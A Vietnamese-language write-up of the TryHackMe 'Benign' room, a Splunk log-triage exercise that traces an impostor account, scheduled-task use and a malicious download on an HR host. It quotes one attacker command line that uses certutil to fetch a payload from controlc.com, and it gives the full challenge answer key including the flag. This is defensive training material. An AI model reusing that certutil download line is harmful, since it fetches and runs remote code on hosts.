# Benign — TryHackMe Write-up

> **Room:** [Benign](https://tryhackme.com/room/benign) · **Module:** SIEM Triage for SOC · **Loại:** Challenge · **Độ khó:** Medium
>
> **Mục tiêu:** Điều tra log **host-centric** trên Splunk để tìm process thực thi đáng ngờ và xác định host bị xâm nhập.

---

## Kịch bản

IDS của khách hàng phát hiện một process thực thi đáng ngờ, cho thấy **một host thuộc phòng HR đã bị xâm nhập**. Một số công cụ thu thập thông tin mạng / scheduled task đã được chạy. Do tài nguyên hạn chế, chỉ lấy được log **process creation (Event ID 4688)**, được ingest vào index **`win_eventlogs`**.

### Thông tin mạng

| Phòng ban | Người dùng |
| :--- | :--- |
| **IT** | James, Moin, Katrina |
| **HR** | Haroon, Chris, Diana |
| **Marketing** | Bell, Amelia, Deepak |

Các field quan trọng: `UserName`, `HostName`, `ProcessName`, `CommandLine`, `EventTime`.

---

## Điều tra & câu hỏi

### Q1: How many logs are ingested from the month of March, 2022?

Đặt time range **01/03/2022 → 31/03/2022**:

```spl
index=win_eventlogs
```

> **Đáp án:** `13959`

### Q2: Imposter Alert: There seems to be an imposter account observed in the logs, what is the name of that user?

Liệt kê toàn bộ username và so với danh sách nhân viên:

```spl
index=win_eventlogs | stats count by UserName
```

→ Có 11 user nhưng chỉ có 9 người trong danh sách. Một tài khoản thay chữ **`i` bằng số `1`** để giả mạo `Amelia`.

> **Đáp án:** `Amel1a`

### Q3: Which user from the HR department was observed to be running scheduled tasks?

```spl
index=win_eventlogs ProcessName="*schtasks.exe"
| stats count by UserName
```

→ 87 kết quả: 3 user IT và **1 user HR**.

> **Đáp án:** `Chris.fort`

### Q4: Which user from the HR department executed a system process (LOLBIN) to download a payload from a file-sharing host?

Lọc user HR và xem command line có chứa URL:

```spl
index=win_eventlogs UserName IN ("haroon", "Chris.fort", "Daina")
| table _time UserName HostName ProcessName CommandLine
| dedup UserName CommandLine
```

> **Đáp án:** `haroon`

### Q5: To bypass the security controls, which system process (lolbin) was used to download a payload from the internet?

Command line tìm được:

```cmd
certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe
```

| Tham số | Ý nghĩa |
| :--- | :--- |
| `-urlcache` | Dùng chức năng URL cache để tải object từ xa |
| `-f` | Ép tải lại (force) |
| URL | Nơi chứa payload |
| `benign.exe` | Tên file lưu trên máy |

> **Đáp án:** `certutil.exe`

### Q6: What was the date that this binary was executed by the infected host? format (YYYY-MM-DD)

```spl
index=win_eventlogs ProcessName="*certutil.exe"
| table EventTime UserName HostName CommandLine
```

> **Đáp án:** `2022-03-04`

### Q7: Which third-party site was accessed to download the malicious payload?

> **Đáp án:** `controlc.com`

### Q8: What is the name of the file that was saved on the host machine from the C2 server during the post-exploitation phase?

> **Đáp án:** `benign.exe`

### Q9: The suspicious file downloaded from the C2 server contained malicious content with the pattern THM{..........}; what is that pattern?

Truy cập URL trong command line để xem nội dung.

> **Đáp án:** `THM{KJ&*H^B0}`

### Q10: What is the URL that the infected host connected to?

> **Đáp án:** `https://controlc.com/e4d11035`

> ⚠️ Một vài write-up ghi ID khác (`548ab556`). Hãy lấy chính xác URL trong `CommandLine` ở log của bạn.

---

## Chuỗi tấn công

```text
Tài khoản giả mạo "Amel1a" xuất hiện
        │
Chris.fort (HR) chạy schtasks  ──► persistence / recon
        │
haroon (HR) chạy certutil.exe -urlcache  ──► tải payload từ controlc.com (2022-03-04)
        │
Lưu thành benign.exe trên host  ──► post-exploitation
```

**IOC:** `controlc.com/e4d11035`, `benign.exe`, tài khoản `Amel1a`, `certutil.exe -urlcache`.

## Tổng hợp đáp án

| # | Câu hỏi | Đáp án |
| :-: | :--- | :--- |
| 1 | Số log tháng 3/2022 | `13959` |
| 2 | Tài khoản giả mạo | `Amel1a` |
| 3 | User HR chạy scheduled task | `Chris.fort` |
| 4 | User HR dùng LOLBin tải payload | `haroon` |
| 5 | LOLBin được dùng | `certutil.exe` |
| 6 | Ngày thực thi | `2022-03-04` |
| 7 | Trang bên thứ ba | `controlc.com` |
| 8 | Tên file được lưu | `benign.exe` |
| 9 | Pattern trong file | `THM{KJ&*H^B0}` |
| 10 | URL kết nối tới | `https://controlc.com/e4d11035` |
